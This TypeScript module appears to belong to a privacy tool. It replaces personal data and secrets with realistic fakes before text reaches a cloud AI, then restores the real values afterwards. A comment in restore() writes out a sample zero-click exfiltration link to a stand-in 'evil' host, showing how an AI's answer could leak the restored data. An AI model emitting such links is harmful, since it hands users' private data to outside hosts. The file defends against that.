// The Vault: swaps real values for realistic fakes ("seal") and back ("restore").
// The real<->fake map lives only on this device. Restoring is deterministic string
// mapping: no AI ever rewrites the answer, so nothing can be invented.
import type { EntityType, Span } from '../types';
import { FIRST_NAMES, LAST_NAMES, lookupFirstName, lookupLastName, escapeRe, type Culture, type Gender } from './detect/names';
import { normalizeString } from './detect/normalize';
import { termPattern } from './detect/policy';

export interface Entry {
  real: string;
  fake: string;
  type: EntityType;
}

const DIGITISH: EntityType[] = ['PHONE', 'CARD', 'IBAN', 'IP'];
const FICTIONAL_ORGS = ['Contoso', 'Fabrikam', 'Northwind Traders', 'Woodgrove Bank', 'Tailspin Toys', 'Litware', 'Adventure Works', 'Wingtip Toys', 'Proseware', 'Lucerne Publishing', 'Alpine Ski House', 'Coho Winery'];
const ANIMALS = ['Heron', 'Lynx', 'Otter', 'Falcon', 'Ibis', 'Gazelle', 'Fennec', 'Orca', 'Puma', 'Kestrel', 'Bison', 'Marten'];
const ADDRESSES = ['14 Rue des Orangers, Rabat', '7 Avenue des Palmiers, Casablanca', '22 Elm Street, Springfield', '3 Rue du Moulin, Lyon', '18 Derb Lalla Aicha, Fès'];
const TEST_CARDS = ['4111111111111111', '5555555555554444', '4000056655665556', '6011111111111117', '378282246310005', '5105105105105100'];

const rnd = (n: number) => {
  const a = new Uint32Array(1);
  crypto.getRandomValues(a);
  return a[0] % n;
};
const pick = <T,>(arr: T[]) => arr[rnd(arr.length)];
const randDigits = (n: number) => Array.from({ length: n }, () => rnd(10)).join('');
const stripAccents = (s: string) => s.normalize('NFD').replace(/\p{M}/gu, '');

export function keyOf(value: string, type: EntityType): string {
  const v = normalizeString(value);
  if (DIGITISH.includes(type) || type === 'NATIONAL_ID') return type + ':' + v.replace(/[^\p{L}\p{N}]/gu, '').toUpperCase();
  if (type === 'POLICY') return 'POLICY:' + stripAccents(v.toLowerCase()).replace(/[^\p{L}\p{N}]/gu, '');
  return stripAccents(v.replace(/\s+/g, ' ').trim().toLowerCase());
}

// separators people (or attackers) put between digits: space . / - : soft hyphen, zero-width
const DIGIT_SEP = '[\\s./:\\-\\u00AD\\u200B-\\u200F\\u2060\\uFEFF]{0,2}';

/** Regex source that matches a value even if separators/spaces change. */
export function flexiblePattern(value: string, type: EntityType): string {
  if (DIGITISH.includes(type)) {
    const chars = [...value.replace(/[^\p{L}\p{N}+]/gu, '')];
    return chars.map(escapeRe).join(DIGIT_SEP);
  }
  if (type === 'POLICY' && /[\p{L}\p{N}]/u.test(value)) return termPattern(value);
  return value.trim().split(/\s+/).map(escapeRe).join('\\s+');
}

/** Character ranges of links in a text: restoring real data inside them would hand it to that host. */
export function linkRanges(text: string): [number, number][] {
  const out: [number, number][] = [];
  for (const m of text.matchAll(/\b(?:https?|ftp|wss?):\/\/[^\s<>"'`]+|\bwww\.[^\s<>"'`]+|\]\([^)\s]+\)|\b(?:src|href|action)\s*=\s*["']?[^\s"'>]+/gi))
    out.push([m.index!, m.index! + m[0].length]);
  return out;
}

export class Vault {
  entries = new Map<string, Entry>(); // key(real) -> entry
  private fakes = new Set<string>(); // lowercase fakes
  dateOffsetDays: number;
  private cardIdx = 0;
  private secretIdx = 0;

  constructor(dateOffsetDays?: number) {
    this.dateOffsetDays = dateOffsetDays ?? (rnd(2) ? 1 : -1) * (30 + rnd(300));
  }

  toJSON() {
    return { entries: [...this.entries.values()], dateOffsetDays: this.dateOffsetDays, cardIdx: this.cardIdx, secretIdx: this.secretIdx };
  }
  static fromJSON(j: any): Vault {
    const v = new Vault(j?.dateOffsetDays);
    for (const e of j?.entries ?? []) {
      // upgrade sessions saved before realistic secret fakes existed
      if (e?.type === 'SECRET' && /^REDACTED_SECRET_\d+$/.test(e.fake)) v.add({ ...e, fake: fakeSecret(e.real) });
      else v.add(e);
    }
    v.cardIdx = j?.cardIdx ?? 0;
    v.secretIdx = j?.secretIdx ?? 0;
    return v;
  }

  get size() {
    return this.entries.size;
  }

  private add(e: Entry) {
    this.entries.set(keyOf(e.real, e.type), e);
    this.fakes.add(e.fake.toLowerCase());
  }

  lookup(real: string, type: EntityType) {
    return this.entries.get(keyOf(real, type));
  }

  isFake(s: string) {
    return this.fakes.has(s.toLowerCase());
  }

  allFakes(): string[] {
    return [...this.entries.values()].map((e) => e.fake);
  }

  /** Get or create the fake for a real value. `context` = full user text, used to avoid collisions. */
  fakeFor(real: string, type: EntityType, context: string): Entry {
    const existing = this.lookup(real, type);
    if (existing) return existing;
    // compare normalized forms: "4111​1111…" (zero-width) and "4111 1111\n…" ARE "4111 1111 1111 1111"
    const ctx = normalizeString(context).toLowerCase();
    const ctxKey = ctx.replace(/[^\p{L}\p{N}]/gu, '');
    const realKey = keyOf(real, type);
    let fake = '';
    for (let i = 0; i < 25; i++) {
      fake = this.generate(real, type);
      const f = fake.toLowerCase();
      const digitish = DIGITISH.includes(type) || type === 'NATIONAL_ID';
      const inContext = digitish ? ctxKey.includes(f.replace(/[^\p{L}\p{N}]/gu, '')) : ctx.includes(f);
      if (keyOf(fake, type) !== realKey && !this.fakes.has(f) && !inContext && !this.collidesWithReal(f)) break;
    }
    const entry = { real, fake, type };
    this.add(entry);
    if (type === 'PERSON') this.mapNameParts(real, fake, context);
    return entry;
  }

  private collidesWithReal(f: string) {
    for (const e of this.entries.values()) if (e.real.toLowerCase() === f) return true;
    return false;
  }

  /** "Youssef Alami" -> "Karim Bennani" also maps "Youssef" -> "Karim" and "Alami" -> "Bennani". */
  private mapNameParts(real: string, fake: string, context: string) {
    const r = real.trim().split(/\s+/);
    const f = fake.trim().split(/\s+/);
    if (r.length < 2 || f.length < 2) return;
    const pairs: [string, string][] = [
      [r[0], f[0]],
      [r[r.length - 1], f[f.length - 1]],
    ];
    for (const [rp, fp] of pairs) {
      if (rp.length < 3 || this.lookup(rp, 'PERSON')) continue;
      if (context.toLowerCase().includes(fp.toLowerCase()) && !context.toLowerCase().includes(rp.toLowerCase())) continue;
      this.add({ real: rp, fake: fp, type: 'PERSON' });
    }
  }

  private generate(rawReal: string, type: EntityType): string {
    // build fakes from the normalized value: Arabic-Indic / full-width digits become ASCII,
    // invisible characters go away (a fake must never carry the real digits through)
    const real = DIGITISH.includes(type) || type === 'NATIONAL_ID' ? normalizeString(rawReal) : rawReal;
    switch (type) {
      case 'PERSON':
        return this.fakePerson(real);
      case 'EMAIL': {
        const c: Culture = pick(['MA', 'FR', 'EN']);
        const first = pick(FIRST_NAMES[c][pick(['m', 'f'] as Gender[])]);
        const last = pick(LAST_NAMES[c]);
        return `${stripAccents(first).toLowerCase()}.${stripAccents(last).toLowerCase().replace(/\s+/g, '')}@example.com`;
      }
      case 'PHONE':
        return fakePhone(real);
      case 'CARD': {
        const card = TEST_CARDS[this.cardIdx++ % TEST_CARDS.length];
        const sep = real.match(/\d([ -])\d/)?.[1] ?? ' ';
        return card.replace(/(\d{4})(?=\d)/g, `$1${sep}`);
      }
      case 'IBAN': {
        const compact = real.replace(/\s+/g, '');
        if (/^\d+$/.test(compact)) return groupLike(real, randDigits(compact.length)); // Moroccan RIB
        // check digits "00" are never valid, so this can never be a real account
        const body = compact.slice(4).replace(/[0-9]/g, () => String(rnd(10)));
        return groupLike(real, compact.slice(0, 2) + '00' + body);
      }
      case 'NATIONAL_ID': {
        if (/^\d{3}-\d{2}-\d{4}$/.test(real)) return `9${randDigits(2)}-${randDigits(2)}-${randDigits(4)}`; // 9xx: never issued
        return real
          .replace(/[A-Z]/g, () => String.fromCharCode(65 + rnd(26)))
          .replace(/[a-z]/g, () => String.fromCharCode(97 + rnd(26)))
          .replace(/\d/g, () => String(rnd(10)));
      }
      case 'IP':
        if (real.includes(':')) return `2001:db8::${(rnd(0xffff) + 1).toString(16)}:${(rnd(0xffff) + 1).toString(16)}`; // RFC 3849 documentation range
        return `${pick(['192.0.2', '198.51.100', '203.0.113'])}.${1 + rnd(254)}`; // TEST-NET, reserved
      case 'SECRET':
        // a fake in the SAME format as the real one: the model treats it as a real key/password
        // instead of commenting on "masked placeholders", and the answer reads naturally after restore
        return fakeSecret(real);
      case 'DATE':
        return shiftDate(real, this.dateOffsetDays) ?? real;
      case 'ORG':
        return pick(FICTIONAL_ORGS);
      case 'ADDRESS':
        return pick(ADDRESSES);
      case 'POLICY':
      default: {
        if (/^(project|projet|operation|opération)\b/i.test(real)) return `${real.split(/[\s\-_.·]+/)[0]} ${pick(ANIMALS)}`;
        if (/\.(internal|corp|local|lan)\b/i.test(real)) return `host-${rnd(900) + 100}.example.internal`;
        if (/^[A-Z]{2,}-\d+$/.test(real)) return real.replace(/\d/g, () => String(rnd(10)));
        if (/^[\p{L}&'’ \-_.]{2,40}$/u.test(real) && real.trim().split(/[\s\-_.]+/).length <= 4) return pick(FICTIONAL_ORGS); // client / company names
        return `Term-${pick(ANIMALS)}`;
      }
    }
  }

  private fakePerson(real: string): string {
    const words = real.trim().split(/\s+/);
    const arabic = /[؀-ۿ]/.test(real);
    // reuse existing part mappings to stay consistent across messages
    const firstMap = this.lookup(words[0], 'PERSON');
    const lastMap = words.length > 1 ? this.lookup(words[words.length - 1], 'PERSON') : undefined;
    const info = lookupFirstName(words[0]);
    const lastCulture = lookupLastName(words[words.length - 1]);
    const culture: Culture = arabic ? 'AR' : info?.culture ?? lastCulture ?? 'EN';
    const gender: Gender = info?.gender ?? pick(['m', 'f'] as Gender[]);
    const fFirst = firstMap?.fake ?? pick(FIRST_NAMES[culture][gender].filter((n) => n.toLowerCase() !== words[0].toLowerCase()));
    const fLast = lastMap?.fake ?? pick(LAST_NAMES[culture].filter((n) => n.toLowerCase() !== words[words.length - 1].toLowerCase()));
    if (words.length === 1) return lastCulture && !info ? fLast : fFirst;
    return `${fFirst} ${fLast}`;
  }

  /** Replace every occurrence of every known real value (not only the detected spans). */
  seal(text: string, spans: Span[]): { sealed: string; used: Entry[] } {
    const used = new Map<string, Entry>();
    // 1) exact positions of what was detected (survives invisible chars inside a value)
    const cuts: { start: number; end: number; entry: Entry; m: string }[] = [];
    for (const s of spans) {
      const entry = this.fakeFor(s.value, s.type, text);
      cuts.push({ start: s.start, end: s.end, entry, m: text.slice(s.start, s.end) });
    }
    // 2) every other occurrence of every known real value (earlier messages included)
    const entries = [...this.entries.values()].sort((a, b) => b.real.length - a.real.length);
    if (entries.length) {
      const re = new RegExp(entries.map((e) => `(?<![\\p{L}\\p{N}])(?:${flexiblePattern(e.real, e.type)})(?![\\p{L}\\p{N}])`).join('|'), 'giu');
      for (const mm of text.matchAll(re)) {
        const start = mm.index!;
        const end = start + mm[0].length;
        if (!mm[0] || cuts.some((c) => start < c.end && c.start < end)) continue;
        const e = this.findByReal(mm[0]);
        // names are only names when capitalised ("Said" the person vs "said" the verb)
        if (!e || (e.type === 'PERSON' && /^[a-z]/.test(mm[0]))) continue;
        cuts.push({ start, end, entry: e, m: mm[0] });
      }
    }
    cuts.sort((a, b) => a.start - b.start);
    let sealed = '';
    let pos = 0;
    for (const c of cuts) {
      if (c.start < pos) continue;
      sealed += text.slice(pos, c.start) + matchCase(c.m, c.entry.fake);
      used.set(c.entry.fake, c.entry);
      pos = c.end;
    }
    sealed += text.slice(pos);
    return { sealed, used: [...used.values()] };
  }

  private findByReal(m: string): Entry | undefined {
    for (const t of ['PERSON', 'EMAIL', 'POLICY', 'ORG', 'ADDRESS', 'SECRET', 'DATE'] as EntityType[]) {
      const e = this.entries.get(keyOf(m, t));
      if (e) return e;
    }
    for (const t of [...DIGITISH, 'NATIONAL_ID'] as EntityType[]) {
      const e = this.entries.get(keyOf(m, t));
      if (e) return e;
    }
    // obfuscated / spelled variants are stored verbatim
    for (const e of this.entries.values()) if (e.real.toLowerCase() === m.toLowerCase()) return e;
    return undefined;
  }

  /** Put the real values back. Returns what was restored and fakes that came back altered. */
  restore(answer: string): { text: string; restored: number; unrestored: string[] } {
    const entries = [...this.entries.values()].sort((a, b) => b.fake.length - a.fake.length);
    if (!entries.length) return { text: answer, restored: 0, unrestored: [] };
    const byFake = new Map<string, Entry>();
    for (const e of entries) byFake.set(keyOf(e.fake, e.type), e);
    const re = new RegExp(entries.map((e) => `(?<![\\p{L}\\p{N}])(?:${flexiblePattern(e.fake, e.type)})(?![\\p{L}\\p{N}])`).join('|'), 'giu');
    let restored = 0;
    // Never put real data inside a link the AI wrote: `![x](https://evil/?d=<fake>)` would
    // otherwise become a zero-click exfiltration of the real value. The fake stays there.
    const links = linkRanges(answer);
    const inLink = (i: number) => links.some(([s, e]) => i >= s && i < e);
    const text = answer.replace(re, (m, ...args) => {
      const offset = args[args.length - 2] as number;
      if (inLink(offset)) return m;
      let e: Entry | undefined;
      for (const t of new Set(entries.map((x) => x.type))) {
        e = byFake.get(keyOf(m, t));
        if (e) break;
      }
      if (!e) return m;
      restored++;
      return e.real;
    });
    // near-misses: the cloud reformatted a fake so it could not be matched exactly
    const unrestored: string[] = [];
    // fakes deliberately left inside links are reported by the link check, not here
    let scan = text;
    for (const [s, e] of linkRanges(text)) scan = scan.slice(0, s) + ' '.repeat(e - s) + scan.slice(e);
    for (const e of entries) {
      if (DIGITISH.includes(e.type)) {
        const tail = e.fake.replace(/\D/g, '').slice(-6);
        if (tail.length === 6 && new RegExp(tail.split('').join('[\\s.\\-]?')).test(scan)) unrestored.push(e.fake);
      } else if (e.type === 'EMAIL') {
        const local = e.fake.split('@')[0];
        if (scan.toLowerCase().includes(local)) unrestored.push(e.fake);
      } else if (e.type === 'PERSON' || e.type === 'POLICY' || e.type === 'ORG') {
        const f = stripAccents(e.fake.toLowerCase());
        if (f.length >= 4 && stripAccents(scan.toLowerCase()).includes(f) && !scan.includes(e.real)) unrestored.push(e.fake);
      }
    }
    return { text, restored, unrestored: [...new Set(unrestored)] };
  }
}

// ---------- format-preserving secret fakes ----------
const UPPER = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';
const LOWER = 'abcdefghijklmnopqrstuvwxyz';
const SYMBOLS = '!@#$%&*?';
/** Vendor prefixes kept as-is so the fake is recognisably "a Stripe key", "an AWS key id"... */
const SECRET_PREFIX =
  /^(?:sk-(?:proj-|ant-(?:api\d\d-)?|svcacct-)?|[rs]k_(?:live|test)_|AIza|ya29\.|GOCSPX-|gh[pousr]_|github_pat_|glpat-|AKIA|ASIA|xox[abposr]-|xapp-|SG\.|npm_|hf_|r8_|eyJ)/;

/** Replace every letter/digit with a random one of the same kind; optionally symbols too. */
function scramble(s: string, symbols = false): string {
  return s.replace(/[A-Za-z0-9]|[!@#$%&*?]/g, (c) => {
    if (/[A-Z]/.test(c)) return UPPER[rnd(26)];
    if (/[a-z]/.test(c)) return LOWER[rnd(26)];
    if (/\d/.test(c)) return String(rnd(10));
    return symbols ? SYMBOLS[rnd(SYMBOLS.length)] : c;
  });
}

export function fakeSecret(real: string): string {
  // private key block: keep the armour, randomise the body
  const pem = real.match(/^(-----BEGIN [A-Z ]+-----)([\s\S]*?)(-----END [A-Z ]+-----)$/);
  if (pem) return pem[1] + scramble(pem[2]) + pem[3];
  // links (webhooks, signed URLs): keep scheme, host and parameter names; randomise ids and values
  const url = real.match(/^([a-z][a-z0-9+.-]*:\/\/[^/\s?#]+)(.*)$/i);
  if (url) return url[1] + url[2].replace(/[A-Za-z0-9_-]{6,}/g, (seg) => scramble(seg));
  // hex tokens stay hex
  if (/^[0-9a-f]{12,}$/i.test(real)) {
    const hex = real === real.toUpperCase() ? '0123456789ABCDEF' : '0123456789abcdef';
    return real.replace(/./g, () => hex[rnd(16)]);
  }
  const prefix = real.match(SECRET_PREFIX)?.[0] ?? '';
  // known token formats: keep the prefix and separators; passwords: also vary the symbols
  return prefix + scramble(real.slice(prefix.length), !prefix);
}

function matchCase(src: string, fake: string) {
  if (src.length > 2 && src === src.toUpperCase() && /[A-Z]/.test(src)) return fake.toUpperCase();
  return fake;
}

function groupLike(original: string, compactNew: string): string {
  // keep the original spacing pattern
  let i = 0;
  return original.replace(/[A-Za-z0-9]/g, () => compactNew[i++] ?? '');
}

function fakePhone(real: string): string {
  const spelled = /[a-zé]/i.test(real);
  if (spelled) return `06 ${randDigits(2)} ${randDigits(2)} ${randDigits(2)} ${randDigits(2)}`;
  // keep country prefix and first national digit, randomise the rest, keep separators
  const m = real.match(/^(\+\d{1,3}|00\d{1,3}|0)?([\s.-]?\(?\d)/);
  const keep = m ? m[0].length : 0;
  const head = real.slice(0, keep);
  const tail = real.slice(keep).replace(/\d/g, () => String(rnd(10)));
  return head + tail;
}

export function shiftDate(s: string, days: number): string | null {
  let d: Date, fmt: (d: Date) => string;
  const pad = (n: number) => String(n).padStart(2, '0');
  let m = s.match(/^(\d{4})-(\d{2})-(\d{2})$/);
  if (m) {
    d = new Date(Date.UTC(+m[1], +m[2] - 1, +m[3]));
    fmt = (x) => `${x.getUTCFullYear()}-${pad(x.getUTCMonth() + 1)}-${pad(x.getUTCDate())}`;
  } else if ((m = s.match(/^(\d{1,2})([/.-])(\d{1,2})\2(\d{2,4})$/))) {
    const [, a, sep, b, y] = m;
    const year = y.length === 2 ? 2000 + +y : +y;
    const dayFirst = +b <= 12 || +a > 12 ? +a > 12 || +b <= 12 : false; // D/M/Y unless impossible
    const day = dayFirst ? +a : +b;
    const mon = dayFirst ? +b : +a;
    d = new Date(Date.UTC(year, mon - 1, day));
    fmt = (x) => {
      const dd = pad(x.getUTCDate());
      const mm = pad(x.getUTCMonth() + 1);
      const yy = y.length === 2 ? String(x.getUTCFullYear()).slice(2) : String(x.getUTCFullYear());
      return dayFirst ? `${dd}${sep}${mm}${sep}${yy}` : `${mm}${sep}${dd}${sep}${yy}`;
    };
  } else return null;
  if (isNaN(d.getTime())) return null;
  d.setUTCDate(d.getUTCDate() + days);
  return fmt(d);
}
